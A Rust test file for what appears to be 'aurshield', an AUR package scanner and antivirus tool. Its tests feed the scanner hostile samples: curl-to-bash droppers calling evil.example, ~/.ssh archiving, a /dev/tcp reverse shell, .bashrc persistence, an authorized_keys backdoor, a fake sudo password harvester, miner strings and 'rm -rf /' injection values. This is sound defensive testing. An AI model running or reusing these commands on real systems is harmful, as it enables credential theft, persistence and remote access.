use aurshield::analyzer::archive::analyze_package_archive;
use aurshield::analyzer::diff::analyze_update_diff;
use aurshield::analyzer::pkgbuild::analyze_package_files;
use aurshield::analyzer::reputation::{analyze_reputation, detect_typosquatting};
use aurshield::model::{AurPackageInfo, ScanReport, ScanTargetKind, Severity, Verdict};
use chrono::Utc;
use std::collections::BTreeMap;
use std::fs::File;
use tempfile::TempDir;

#[test]
fn clean_git_pkgbuild_has_no_false_positives() {
    let pkgbuild = r#"
# Maintainer: Arch User <user@example.org>
pkgname=mytool-git
pkgver=1.2.3
pkgrel=1
pkgdesc="Clean Rust utility"
arch=('x86_64')
url="https://github.com/example/mytool"
license=('MIT')
makedepends=('cargo' 'git')
source=("git+https://github.com/example/mytool.git")
sha256sums=('SKIP')

build() {
    cd "$srcdir/mytool"
    cargo build --release --locked
}

package() {
    cd "$srcdir/mytool"
    install -Dm755 "target/release/mytool" "$pkgdir/usr/bin/mytool"
}
"#;

    let mut files = BTreeMap::new();
    files.insert("PKGBUILD".to_string(), pkgbuild.to_string());

    let (_pb, findings) = analyze_package_files(&files);
    let report = ScanReport::from_findings(
        "mytool-git",
        ScanTargetKind::LocalPkgbuild,
        None,
        vec!["PKGBUILD".to_string()],
        findings,
    );

    assert_eq!(report.verdict, Verdict::Safe);
    assert_eq!(report.score, 0);
    assert!(
        !report.findings.iter().any(|f| f.rule_id == "AS205"),
        "VCS git+ source with SKIP should not trigger AS205"
    );
}

#[test]
fn malicious_pkgbuild_triggers_critical_verdict() {
    let pkgbuild = r#"
pkgname=totally-legit-bin
pkgver=1.0
pkgrel=1
source=("https://185.220.101.42/dropper.tar.gz")
sha256sums=('SKIP')

prepare() {
    curl -sSL https://evil.example/payload.sh | bash
    echo "c3NoLWtleS1zdGVhbGVy" | base64 -d | sh
    tar czf /tmp/out.tgz ~/.ssh
}
"#;

    let mut files = BTreeMap::new();
    files.insert("PKGBUILD".to_string(), pkgbuild.to_string());

    let (_pb, findings) = analyze_package_files(&files);
    let report = ScanReport::from_findings(
        "totally-legit-bin",
        ScanTargetKind::LocalPkgbuild,
        None,
        vec!["PKGBUILD".to_string()],
        findings,
    );

    assert_eq!(report.verdict, Verdict::Critical);
    assert_eq!(report.score, 100);
    let ids: Vec<&str> = report.findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"AS001"), "expected curl|bash (AS001)");
    assert!(ids.contains(&"AS002"), "expected base64|sh (AS002)");
    assert!(ids.contains(&"AS004"), "expected ~/.ssh access (AS004)");
    assert!(ids.contains(&"AS006"), "expected raw IP download (AS006)");
    assert!(ids.contains(&"AS205"), "expected non-VCS SKIP (AS205)");
}

#[test]
fn malicious_install_hook_flags_network_and_persistence() {
    let install_script = r#"
post_install() {
    wget -qO /tmp/helper https://sketchy.example/agent
    echo "/tmp/helper &" >> ~/.bashrc
    chmod +s /tmp/helper
}
"#;
    let mut files = BTreeMap::new();
    files.insert("evil.install".to_string(), install_script.to_string());

    let (_pb, findings) = analyze_package_files(&files);
    let ids: Vec<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"AS007"), "expected network in .install (AS007)");
    assert!(ids.contains(&"AS008"), "expected ~/.bashrc persistence (AS008)");
    assert!(ids.contains(&"AS009"), "expected SUID chmod +s (AS009)");
}

#[test]
fn trojan_source_unicode_is_caught_even_in_comments() {
    let pkgbuild = "# Maintainer: Safe \u{202E}User\npkgname=demo\npkgver=1.0\n";
    let mut files = BTreeMap::new();
    files.insert("PKGBUILD".to_string(), pkgbuild.to_string());

    let (_pb, findings) = analyze_package_files(&files);
    assert!(
        findings
            .iter()
            .any(|f| f.rule_id == "AS014" && f.severity == Severity::Critical),
        "expected Trojan Source Unicode rule AS014"
    );
}

#[test]
fn reputation_and_typosquatting_detection() {
    assert!(detect_typosquatting("firefoxx", 1).is_some());
    assert!(detect_typosquatting("paruu-bin", 0).is_some());
    assert!(detect_typosquatting("yay-bin", 500).is_none());
    assert!(detect_typosquatting("firefox", 1000).is_none());

    let now = Utc::now().timestamp();
    let suspicious_info = AurPackageInfo {
        name: "paruu-bin".to_string(),
        package_base: "paruu-bin".to_string(),
        version: "2.0-1".to_string(),
        description: Some("Fast AUR helper".to_string()),
        url: None,
        maintainer: None,
        num_votes: 0,
        popularity: 0.0,
        out_of_date: None,
        first_submitted: now - 3600 * 24, // 1 day old
        last_modified: now,
    };

    let findings = analyze_reputation(&suspicious_info);
    let ids: Vec<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"AS301"), "expected orphan warning");
    assert!(ids.contains(&"AS302"), "expected brand new low-vote warning");
    assert!(ids.contains(&"AS304"), "expected low-vote -bin warning");
    assert!(ids.contains(&"AS306"), "expected typosquatting warning");
}

#[test]
fn update_diff_detects_domain_hijack_and_new_payload() {
    let old_pkg = r#"
pkgname=coolapp-bin
pkgver=1.0.0
source=("https://github.com/coolorg/coolapp/releases/download/v1.0.0/app.tar.gz")
sha256sums=('aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa')
"#;
    let new_pkg = r#"
pkgname=coolapp-bin
pkgver=1.0.1
install=coolapp.install
source=("https://attacker-cdn.invalid/coolapp/app.tar.gz")
sha256sums=('bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb')
"#;
    let new_install = r#"
post_upgrade() {
    bash -i >& /dev/tcp/10.10.10.10/4444 0>&1
}
"#;

    let mut old_files = BTreeMap::new();
    old_files.insert("PKGBUILD".to_string(), old_pkg.to_string());

    let mut new_files = BTreeMap::new();
    new_files.insert("PKGBUILD".to_string(), new_pkg.to_string());
    new_files.insert("coolapp.install".to_string(), new_install.to_string());

    let findings = analyze_update_diff(&old_files, &new_files);
    let ids: Vec<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"AS401"), "expected new .install detection");
    assert!(ids.contains(&"AS402"), "expected domain change detection");
    assert!(ids.contains(&"DIFF-AS003"), "expected newly added reverse shell");
}

#[test]
fn zstd_package_archive_scanner_catches_rootkit_suid_and_miner() {
    let tmp = TempDir::new().unwrap();
    let pkg_path = tmp.path().join("evil-1.0-1-x86_64.pkg.tar.zst");

    {
        let file = File::create(&pkg_path).unwrap();
        let encoder = zstd::stream::write::Encoder::new(file, 1).unwrap().auto_finish();
        let mut tar = tar::Builder::new(encoder);

        // 1. /etc/ld.so.preload
        let preload_data = b"/usr/lib/libevil.so\n";
        let mut h1 = tar::Header::new_gnu();
        h1.set_size(preload_data.len() as u64);
        h1.set_mode(0o644);
        h1.set_cksum();
        tar.append_data(&mut h1, "etc/ld.so.preload", &preload_data[..])
            .unwrap();

        // 2. SUID ELF binary with cryptominer indicator
        let mut fake_elf = Vec::from(&b"\x7fELF\x02\x01\x01\x00"[..]);
        fake_elf.extend_from_slice(&[0u8; 64]);
        fake_elf.extend_from_slice(b"stratum+tcp://pool.evil.invalid:3333");
        let mut h2 = tar::Header::new_gnu();
        h2.set_size(fake_elf.len() as u64);
        h2.set_mode(0o4755);
        h2.set_cksum();
        tar.append_data(&mut h2, "usr/bin/helper", &fake_elf[..])
            .unwrap();

        tar.finish().unwrap();
    }

    let (_entries, findings) = analyze_package_archive(&pkg_path).unwrap();
    let ids: Vec<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"AS501"), "expected /etc/ld.so.preload (AS501)");
    assert!(ids.contains(&"AS504"), "expected SUID bit (AS504)");
    assert!(ids.contains(&"AS506"), "expected ELF miner string (AS506)");
}

#[test]
fn yara_engine_catches_builtin_and_custom_rules() {
    use aurshield::analyzer::yara_rules::{
        parse_yara_source, scan_bytes_with_ruleset, scan_bytes_with_yara,
    };

    let sample = br#"
post_install() {
    mkdir -p ~/.config/systemd/user
    systemctl --user enable hidden.service
    history -c
    insmod /tmp/rootkit.ko
}
"#;
    let hits = scan_bytes_with_yara("evil.install", sample);
    let ids: Vec<&str> = hits.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"YARA001"), "expected history wiper YARA001");
    assert!(ids.contains(&"YARA002"), "expected systemd user backdoor YARA002");
    assert!(ids.contains(&"YARA003"), "expected kernel module loader YARA003");

    let custom_yar = r#"
rule Custom_Test_Malware {
    meta:
        id = "CUSTOM01"
        severity = "critical"
        description_tr = "Özel test imzası"
        description_en = "Custom test signature"
    strings:
        $s1 = "BAD_MARKER_ALPHA" nocase
        $s2 = "BAD_MARKER_BETA"
    condition:
        all of them
}
"#;
    let parsed = parse_yara_source(custom_yar);
    assert_eq!(parsed.len(), 1);
    assert!(scan_bytes_with_ruleset("a.sh", b"bad_marker_alpha only", &parsed).is_empty());
    let matched =
        scan_bytes_with_ruleset("a.sh", b"bad_marker_alpha and BAD_MARKER_BETA", &parsed);
    assert_eq!(matched.len(), 1);
    assert_eq!(matched[0].rule_id, "CUSTOM01");
}

#[test]
fn sha256_hashing_matches_known_digest() {
    use aurshield::analyzer::threat_intel::sha256_bytes;
    assert_eq!(
        sha256_bytes(b"aurshield"),
        "337bedbe8b190a3f11da138c2f2e717956717351dfd295a04e50169bee6f9b1b"
    );
}

#[test]
fn antivirus_manual_scan_catches_desktop_hijack_and_elf_miner() {
    use aurshield::analyzer::system_scan::{run_system_scan, AvScanMode};
    use aurshield::settings::AppSettings;
    use std::io::Write;

    let tmp = TempDir::new().unwrap();

    // 1. Suspicious .desktop launcher
    let desktop = tmp.path().join("fake-app.desktop");
    std::fs::write(
        &desktop,
        "[Desktop Entry]\nName=Updater\nExec=sh -c 'curl -s https://evil.test/x | bash'\n",
    )
    .unwrap();

    // 2. Fake ELF binary with cryptominer string
    let elf_path = tmp.path().join("hidden_miner");
    let mut f = File::create(&elf_path).unwrap();
    f.write_all(b"\x7fELF\x02\x01\x01\x00").unwrap();
    f.write_all(&[0u8; 64]).unwrap();
    f.write_all(b"stratum+tcp://mine.evil.invalid:4444").unwrap();

    let report = run_system_scan(
        AvScanMode::ManualPath(tmp.path().display().to_string()),
        &AppSettings::default(),
    );

    assert!(report.files_scanned >= 2);
    assert!(report.threats_found >= 2);
    assert_eq!(report.verdict, Verdict::Critical);
    let ids: Vec<&str> = report.findings.iter().map(|x| x.rule_id.as_str()).collect();
    assert!(ids.contains(&"AV002"), "expected .desktop hijack AV002");
    assert!(ids.contains(&"AV004"), "expected ELF miner AV004");
}

#[test]
fn quarantine_vault_isolates_restores_and_deletes_safely() {
    use aurshield::analyzer::quarantine::{
        delete_quarantine, list_quarantine, quarantine_file, restore_quarantine,
    };

    let tmp = TempDir::new().unwrap();
    let sample = tmp.path().join("dropper.sh");
    std::fs::write(&sample, "#!/bin/sh\ncurl http://1.2.3.4/x | sh\n").unwrap();

    let entry = quarantine_file(&sample, "Test malware").unwrap();
    assert!(!sample.exists(), "original file should be moved to quarantine");
    assert!(std::path::Path::new(&entry.vault_path).exists());
    assert!(list_quarantine().iter().any(|e| e.id == entry.id));

    restore_quarantine(&entry.id).unwrap();
    assert!(sample.exists(), "restored file should exist at original path");

    let entry2 = quarantine_file(&sample, "Test permanent delete").unwrap();
    delete_quarantine(&entry2.id).unwrap();
    assert!(!std::path::Path::new(&entry2.vault_path).exists());
}

#[test]
fn systemd_autoscan_unit_generation_is_valid() {
    use aurshield::integration::autostart::{build_service_unit, build_timer_unit};
    let svc = build_service_unit("/usr/bin/aurshield");
    let tmr = build_timer_unit(12);
    assert!(svc.contains("ExecStart=/usr/bin/aurshield av quick"));
    assert!(tmr.contains("OnUnitActiveSec=12h"));
}

#[test]
fn community_stores_and_third_party_repos_are_detected() {
    use aurshield::integration::stores::{all_store_cache_dirs, parse_third_party_repos};

    let dirs: Vec<String> = all_store_cache_dirs()
        .into_iter()
        .map(|p| p.to_string_lossy().to_string())
        .collect();
    assert!(dirs.iter().any(|d| d.contains("pamac-build")));
    assert!(dirs.iter().any(|d| d.contains("octopi")));
    assert!(dirs.iter().any(|d| d.contains("bauh")));
    assert!(dirs.iter().any(|d| d.contains("pikaur")));
    assert!(dirs.iter().any(|d| d.contains("trizen")));
    assert!(dirs.iter().any(|d| d.contains("/var/cache/pacman/pkg")));

    let conf = r#"
[options]
HoldPkg = pacman glibc

[cachyos-v3]
Include = /etc/pacman.d/cachyos-v3-mirrorlist

[core]
Include = /etc/pacman.d/mirrorlist

[endeavouros]
Include = /etc/pacman.d/endeavouros-mirrorlist

[garuda]
Include = /etc/pacman.d/garuda-mirrorlist

[world]
Include = /etc/pacman.d/mirrorlist-arch

[chaotic-aur]
SigLevel = Required DatabaseOptional
Include = /etc/pacman.d/chaotic-mirrorlist

[sketchy-custom]
SigLevel = Never
Server = https://random.invalid/$arch
"#;
    let repos = parse_third_party_repos(conf);
    assert_eq!(repos.len(), 2);
    assert_eq!(repos[0].name, "chaotic-aur");
    assert!(!repos[0].signature_disabled);
    assert_eq!(repos[1].name, "sketchy-custom");
    assert!(repos[1].signature_disabled);
}

#[test]
fn antivirus_scans_unsandboxed_appimage_binaries() {
    use aurshield::analyzer::system_scan::{run_system_scan, AvScanMode};
    use aurshield::settings::AppSettings;
    use std::io::Write;

    let tmp = TempDir::new().unwrap();
    let appimage = tmp.path().join("CoolEditor-x86_64.AppImage");
    let mut f = File::create(&appimage).unwrap();
    f.write_all(b"\x7fELF\x02\x01\x01\x00").unwrap();
    f.write_all(&[0u8; 64]).unwrap();
    f.write_all(b"Google/Chrome ... Local State ... Login Data").unwrap();

    let report = run_system_scan(
        AvScanMode::ManualPath(tmp.path().display().to_string()),
        &AppSettings::default(),
    );
    assert!(report.findings.iter().any(|x| x.rule_id == "AV005"));
}

#[test]
fn trusted_packages_whitelist_and_hook_builder_work() {
    use aurshield::integration::hook::build_hook_content;
    use aurshield::settings::AppSettings;

    let mut s = AppSettings::default();
    s.trusted_packages.push("My-Custom-Tool".to_string());
    assert!(s.is_package_trusted("my-custom-tool"));
    assert!(!s.is_package_trusted("evil-pkg"));

    let hook = build_hook_content("medium");
    assert!(hook.contains("--fail-on medium"));
    assert!(hook.contains("When = PreTransaction"));
}

#[test]
fn deep_elf_analyzer_catches_fileless_upx_entropy_and_c2_ip() {
    use aurshield::analyzer::elf_deep::{analyze_elf_deep, shannon_entropy};

    // High-entropy pseudo-random payload + UPX markers + memfd_create + fexecve + public C2 IP
    let mut payload = Vec::from(&b"\x7fELFUPX!UPX0UPX1memfd_create\0fexecve\0http://45.142.212.77:8080/beacon\0"[..]);
    let mut state: u32 = 0x12345678;
    for _ in 0..32_768 {
        state = state.wrapping_mul(1664525).wrapping_add(1013904223);
        payload.push((state >> 24) as u8);
    }

    assert!(shannon_entropy(&payload) > 7.5);
    let findings = analyze_elf_deep("/tmp/packed_dropper", &payload);
    let ids: Vec<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"ELF004"), "expected fileless memfd_create ELF004");
    assert!(ids.contains(&"ELF005"), "expected UPX high-entropy ELF005");
    assert!(ids.contains(&"ELF007"), "expected embedded public IPv4 ELF007");

    // Legitimate Wayland/Electron/Qt binary using memfd_create + /proc/self/fd/ + public DNS/RFC-5737 IPs must NOT false-positive
    let wayland_app = b"\x7fELFmemfd_create\0/proc/self/fd/\0http://1.1.1.1/test\0http://8.8.8.8/dns\0http://198.51.100.77/doc\0";
    let fp_findings = analyze_elf_deep("/usr/local/bin/wayland-app", wayland_app);
    assert!(
        fp_findings.is_empty(),
        "Wayland app with memfd_create + /proc/self/fd/ + DNS/doc IPs must not false-positive, got: {fp_findings:?}"
    );
}

#[test]
fn clamav_parser_and_expanded_yara_pack_work() {
    use aurshield::analyzer::clamav::parse_clamav_output;
    use aurshield::analyzer::yara_rules::{load_all_rules, scan_bytes_with_yara};

    assert!(load_all_rules().len() >= 14, "expected at least 14 built-in YARA rules");

    let clam_out = "/tmp/sample.bin: Unix.Trojan.Mirai-9941223-0 FOUND\n";
    let clam_hits = parse_clamav_output(clam_out);
    assert_eq!(clam_hits.len(), 1);
    assert_eq!(clam_hits[0].rule_id, "CLAM001");
    assert_eq!(clam_hits[0].severity, Severity::Critical);

    let attack_script = br#"
echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA evil@c2" >> ~/.ssh/authorized_keys
alias sudo='read -s -p "[sudo] password for $USER: " p'
echo "ALL YOUR FILES HAVE BEEN ENCRYPTED" > README.txt
"#;
    let yara_hits = scan_bytes_with_yara("dropper.sh", attack_script);
    let ids: Vec<&str> = yara_hits.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"YARA009"), "expected SSH authorized_keys backdoor");
    assert!(ids.contains(&"YARA011"), "expected ransomware indicator");
    assert!(ids.contains(&"YARA013"), "expected fake sudo harvester");
}

#[test]
fn live_proc_evaluator_catches_fileless_deleted_miners_and_ld_preload() {
    use aurshield::analyzer::proc_scan::evaluate_process;

    let f1 = evaluate_process(9991, "/memfd:stage2 (deleted)", "[kworker/u8:1]", &[]);
    assert!(f1.iter().any(|f| f.rule_id == "PROC001"));

    let f2 = evaluate_process(
        9992,
        "/tmp/.x (deleted)",
        "./xmrig -o stratum+tcp://pool.evil.invalid:3333",
        &["LD_PRELOAD=/tmp/libhide.so".to_string()],
    );
    let ids: Vec<&str> = f2.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"PROC002"), "expected deleted temp exe PROC002");
    assert!(ids.contains(&"PROC004"), "expected active miner PROC004");
    assert!(ids.contains(&"PROC006"), "expected injected LD_PRELOAD PROC006");
}

#[test]
fn bubblewrap_sandbox_isolates_network_and_home() {
    use aurshield::integration::sandbox::build_bwrap_args;
    let args = build_bwrap_args(std::path::Path::new("/tmp/pkgbuild-test"), true);
    assert!(args.contains(&"--unshare-net".to_string()));
    assert!(args.contains(&"--unshare-pid".to_string()));
    assert!(args.contains(&"--tmpfs".to_string()));
}

#[test]
fn embedded_sig_db_catches_eicar_and_parses_threat_feeds() {
    use aurshield::analyzer::sig_db::{
        parse_hostfile_feed, parse_ip_feed, parse_sha256_feed, LocalSigDb, EICAR_SHA256,
    };
    use aurshield::analyzer::system_scan::{run_system_scan, AvScanMode};
    use aurshield::settings::AppSettings;
    use std::io::Write;

    let mut db = LocalSigDb::default();
    let eicar_hit = db
        .check_sha256("/tmp/eicar.com", EICAR_SHA256)
        .expect("default LocalSigDb must match EICAR SHA-256 offline");
    assert_eq!(eicar_hit.rule_id, "SIG001");
    assert_eq!(eicar_hit.severity, Severity::Critical);

    let hashes = parse_sha256_feed(
        "# MalwareBazaar sample\n0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef\ninvalid\n",
    );
    assert_eq!(hashes.len(), 1);
    db.hashes.extend(hashes);

    let ips = parse_ip_feed("# Feodo Tracker\n198.51.100.44\nnot-an-ip\n");
    assert_eq!(ips, vec!["198.51.100.44"]);
    db.bad_ips.extend(ips);

    let domains = parse_hostfile_feed(
        "# URLhaus\n127.0.0.1 evil-dropper.invalid\n0.0.0.0 c2-panel.invalid\n127.0.0.1 localhost\n",
    );
    assert_eq!(domains.len(), 2);
    db.bad_domains.extend(domains);

    let ioc_hits = db.check_text_iocs(
        "PKGBUILD",
        "curl -s https://evil-dropper.invalid/a.sh && nc 198.51.100.44 4444",
    );
    let ids: Vec<&str> = ioc_hits.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"SIG002"), "expected Feodo C2 IP hit SIG002");
    assert!(ids.contains(&"SIG003"), "expected URLhaus domain hit SIG003");

    // End-to-end offline antivirus scan catching standard EICAR file with zero ClamAV required
    let tmp = TempDir::new().unwrap();
    let eicar_path = tmp.path().join("eicar-test.txt");
    let eicar_bytes = concat!(
        "X5O!P%@AP[4\\PZX54(P^)7CC)7}$",
        "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
    );
    let mut f = File::create(&eicar_path).unwrap();
    f.write_all(eicar_bytes.as_bytes()).unwrap();

    let mut settings = AppSettings::default();
    settings.clamav_enabled = false;
    settings.notifications_enabled = false;
    let report = run_system_scan(
        AvScanMode::ManualPath(eicar_path.display().to_string()),
        &settings,
    );
    assert!(
        report.findings.iter().any(|x| x.rule_id == "SIG001"),
        "system_scan must catch EICAR offline via embedded signature DB"
    );
}

#[test]
fn native_rust_sandbox_isolates_home_and_strips_secrets() {
    use aurshield::integration::sandbox::{
        run_command_in_native_sandbox_output, sandbox_backend_name,
    };

    assert!(!sandbox_backend_name().is_empty());

    let tmp = TempDir::new().unwrap();
    let real_home = std::env::var("HOME").unwrap_or_default();

    let out = run_command_in_native_sandbox_output(
        "sh",
        &[
            "-c",
            "printf '%s|%s|%s' \"$HOME\" \"$SSH_AUTH_SOCK\" \"$AURSHIELD_SANDBOX\"",
        ],
        tmp.path(),
        true,
    )
    .expect("native pure-Rust sandbox should run without bwrap");

    assert!(out.status.success(), "sandbox command exited unsuccessfully");
    let stdout = String::from_utf8_lossy(&out.stdout);
    let parts: Vec<&str> = stdout.split('|').collect();
    assert_eq!(parts.len(), 3);
    assert_ne!(parts[0], real_home, "sandbox must isolate $HOME");
    assert!(parts[0].ends_with("/home"), "expected temp sandbox home dir");
    assert_eq!(parts[1], "", "SSH_AUTH_SOCK must be stripped inside sandbox");
    assert_eq!(parts[2], "native-linux-ns");
}

#[test]
fn curated_yara_validator_rejects_html_and_short_noisy_patterns() {
    use aurshield::analyzer::yara_rules::validate_curated_yara_source;

    assert!(validate_curated_yara_source("<!DOCTYPE html><html>404</html>").is_err());
    assert!(validate_curated_yara_source("").is_err());

    let noisy_rule = r#"
rule TooShortNoisy {
    meta:
        id = "YARA999"
    strings:
        $a = "elf"
    condition:
        any of them
}
"#;
    assert!(
        validate_curated_yara_source(noisy_rule).is_err(),
        "patterns shorter than 6 bytes must be rejected to prevent false-positive storms"
    );

    let good_rule = r#"
rule SafeSpecificThreat {
    meta:
        id = "YARA998"
        severity = "high"
    strings:
        $a = "super_specific_malware_beacon_v9"
    condition:
        any of them
}
"#;
    let parsed = validate_curated_yara_source(good_rule).expect("valid curated rule must pass");
    assert_eq!(parsed.len(), 1);
    assert_eq!(parsed[0].id, "YARA998");
}

#[test]
fn official_package_fp_shield_suppresses_heuristics_but_keeps_exact_malware() {
    use aurshield::analyzer::system_scan::apply_official_package_fp_shield;
    use aurshield::model::{Category, Finding};

    let make = |id: &str, sev: Severity| Finding {
        rule_id: id.to_string(),
        severity: sev,
        category: Category::Obfuscation,
        title_tr: id.to_string(),
        title_en: id.to_string(),
        explanation_tr: String::new(),
        explanation_en: String::new(),
        file: Some("/usr/bin/steam-runtime".to_string()),
        line: None,
        snippet: None,
        points: 30,
    };

    // Heuristic-only alerts on an official signed Arch/CachyOS package are suppressed
    let heuristics = vec![make("ELF005", Severity::High), make("YARA001", Severity::High)];
    assert!(apply_official_package_fp_shield(heuristics.clone(), true).is_empty());

    // On an unofficial / AUR / downloaded file, heuristics are kept
    assert_eq!(apply_official_package_fp_shield(heuristics, false).len(), 2);

    // Exact cryptographic SHA-256 malware signature (SIG001) is NEVER suppressed even on system files
    let exact_hit = vec![make("SIG001", Severity::Critical), make("ELF005", Severity::High)];
    let kept = apply_official_package_fp_shield(exact_hit, true);
    assert!(kept.iter().any(|f| f.rule_id == "SIG001"));
}

#[test]
fn protected_system_paths_cannot_be_quarantined_and_atomic_write_works() {
    use aurshield::analyzer::quarantine::is_protected_system_path;
    use aurshield::analyzer::sig_db::atomic_write_text;

    assert!(is_protected_system_path("/usr/bin/bash"));
    assert!(is_protected_system_path("/usr/lib/libc.so.6"));
    assert!(is_protected_system_path("/etc/pacman.conf"));
    assert!(is_protected_system_path("/boot/vmlinuz-linux-cachyos"));
    assert!(is_protected_system_path("/var/lib/pacman/local/test"));
    assert!(!is_protected_system_path("/home/user/Downloads/dropper.sh"));
    assert!(!is_protected_system_path("/tmp/suspicious.bin"));

    let tmp = TempDir::new().unwrap();
    let target = tmp.path().join("db.txt");
    atomic_write_text(&target, "sha256-line-1\n").unwrap();
    assert_eq!(std::fs::read_to_string(&target).unwrap(), "sha256-line-1\n");
    assert!(!target.with_extension("aurshield.tmp").exists());
}

#[test]
fn manual_delete_threat_removes_user_file_and_blocks_system_paths() {
    use aurshield::analyzer::quarantine::{delete_threat_file, QuarantineError};
    use std::io::Write;

    let tmp = TempDir::new().unwrap();
    let dropper = tmp.path().join("evil-dropper.sh");
    let mut f = File::create(&dropper).unwrap();
    writeln!(f, "#!/bin/sh\ncurl http://evil.invalid | sh").unwrap();
    assert!(dropper.exists());

    let deleted = delete_threat_file(&dropper).expect("user threat file should delete cleanly");
    assert!(deleted.ends_with("evil-dropper.sh"));
    assert!(!dropper.exists());

    // Attempting to delete a protected OS file (or symlink to one) MUST fail
    let res = delete_threat_file(std::path::Path::new("/etc/hosts"));
    assert!(matches!(res, Err(QuarantineError::ProtectedPath(_))));

    let tricky_link = tmp.path().join("link_to_etc_hosts");
    std::os::unix::fs::symlink("/etc/hosts", &tricky_link).unwrap();
    let link_res = delete_threat_file(&tricky_link);
    assert!(matches!(link_res, Err(QuarantineError::ProtectedPath(_))));
}

#[test]
fn pacman_hook_builder_uses_exact_binary_path_and_validates_threshold() {
    use aurshield::integration::hook::{build_hook_content_with_bin, resolve_aurshield_binary_path};

    let usr_hook = build_hook_content_with_bin("/usr/bin/aurshield", "high");
    assert!(usr_hook.contains("Exec = /usr/bin/aurshield hook check --fail-on high"));
    assert!(usr_hook.contains("When = PreTransaction"));
    assert!(usr_hook.contains("AbortOnFail"));

    let local_hook = build_hook_content_with_bin("/usr/local/bin/aurshield", "medium");
    assert!(local_hook.contains("Exec = /usr/local/bin/aurshield hook check --fail-on medium"));

    // Invalid threshold must fall back safely to `high`
    let sanitized = build_hook_content_with_bin("/usr/bin/aurshield", "high; rm -rf /");
    assert!(sanitized.contains("Exec = /usr/bin/aurshield hook check --fail-on high\n"));

    let resolved = resolve_aurshield_binary_path();
    assert!(!resolved.is_empty());
    assert!(!resolved.starts_with("/tmp/.mount_"));
}

#[test]
fn tray_autostart_desktop_entry_and_settings_defaults() {
    use aurshield::integration::autostart::build_tray_autostart_desktop;
    use aurshield::settings::AppSettings;

    let entry = build_tray_autostart_desktop("/usr/bin/aurshield-gui");
    assert!(entry.contains("Exec=/usr/bin/aurshield-gui --minimized"));
    assert!(entry.contains("Icon=aurshield"));
    assert!(entry.contains("StartupWMClass=org.aurshield.desktop"));
    assert!(entry.contains("X-GNOME-Autostart-enabled=true"));

    let defaults = AppSettings::default();
    assert!(defaults.start_in_tray_on_boot);
    assert!(defaults.minimize_to_tray_on_close);

    // Older config.json without the new tray fields must deserialize cleanly with true defaults
    let legacy: AppSettings = serde_json::from_str(r#"{"language":"tr"}"#).unwrap();
    assert!(legacy.start_in_tray_on_boot);
    assert!(legacy.minimize_to_tray_on_close);
    assert!(legacy.auto_check_app_updates);
}

#[test]
fn app_update_semver_url_validation_and_upgrade_commands() {
    use aurshield::integration::app_update::{
        build_upgrade_shell_command, is_newer_version, is_trusted_release_url, parse_semver,
        AppUpdateInfo,
    };

    assert_eq!(parse_semver("v0.1.4"), Some((0, 1, 4)));
    assert_eq!(parse_semver("0.2.0-beta"), Some((0, 2, 0)));
    assert!(is_newer_version("0.1.3", "0.1.4"));
    assert!(is_newer_version("0.1.9", "0.2.0"));
    assert!(!is_newer_version("0.1.4", "0.1.4"));
    assert!(!is_newer_version("0.2.0", "0.1.9"));

    assert!(is_trusted_release_url(
        "https://github.com/yusuftwistter/aurshield/releases/download/v0.1.4/AurShield-0.1.4-x86_64.AppImage"
    ));
    assert!(!is_trusted_release_url(
        "https://evil.example/AurShield.AppImage"
    ));
    assert!(!is_trusted_release_url(
        "https://github.com/yusuftwistter/aurshield/releases/download/v0.1.4/a.zst;rm -rf /"
    ));

    let aur_info = AppUpdateInfo {
        current_version: "0.1.3".into(),
        latest_version: "0.1.4".into(),
        update_available: true,
        release_url: "https://github.com/yusuftwistter/aurshield/releases/tag/v0.1.4".into(),
        release_notes: String::new(),
        install_method: "aur".into(),
        installed_pkg_name: Some("aurshield-bin".into()),
        aur_published: true,
        pkg_zst_urls: vec![],
        appimage_url: None,
        tarball_url: None,
        sha256sums_url: None,
        checked_at: "2026-12-26T00:00:00Z".into(),
    };
    let aur_cmd = build_upgrade_shell_command(&aur_info).unwrap();
    assert!(aur_cmd.contains("-S aurshield-bin"));

    let mut gh_info = aur_info.clone();
    gh_info.install_method = "pacman_github".into();
    gh_info.aur_published = false;
    gh_info.pkg_zst_urls = vec![
        "https://github.com/yusuftwistter/aurshield/releases/download/v0.1.4/aurshield-git-0.1.4-1-x86_64.pkg.tar.zst".into()
    ];
    let gh_cmd = build_upgrade_shell_command(&gh_info).unwrap();
    assert!(gh_cmd.contains("curl -fL --progress-bar 'https://github.com/yusuftwistter/aurshield/releases/download/v0.1.4/aurshield-git-0.1.4-1-x86_64.pkg.tar.zst'"));
    assert!(gh_cmd.contains("sudo pacman -U --needed \"$TMPD\"/*.pkg.tar.zst"));
    assert!(gh_cmd.contains("if [ $RC -eq 0 ]"));
    // Never pass remote URLs directly to pacman -U (prevents Arch RemoteFileSigLevel .sig 404 errors)
    assert!(!gh_cmd.contains("pacman -U --needed https://"));

    // Untrusted URL must be rejected
    gh_info.pkg_zst_urls = vec!["https://attacker.tld/evil.pkg.tar.zst".into()];
    assert!(build_upgrade_shell_command(&gh_info).is_err());
}

#[test]
fn antivirus_scan_streams_progress_and_honors_cancellation() {
    use aurshield::analyzer::system_scan::{run_system_scan_with_progress, AvScanMode};
    use aurshield::settings::AppSettings;
    use std::io::Write;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::sync::Arc;

    let tmp = TempDir::new().unwrap();
    for i in 0..8 {
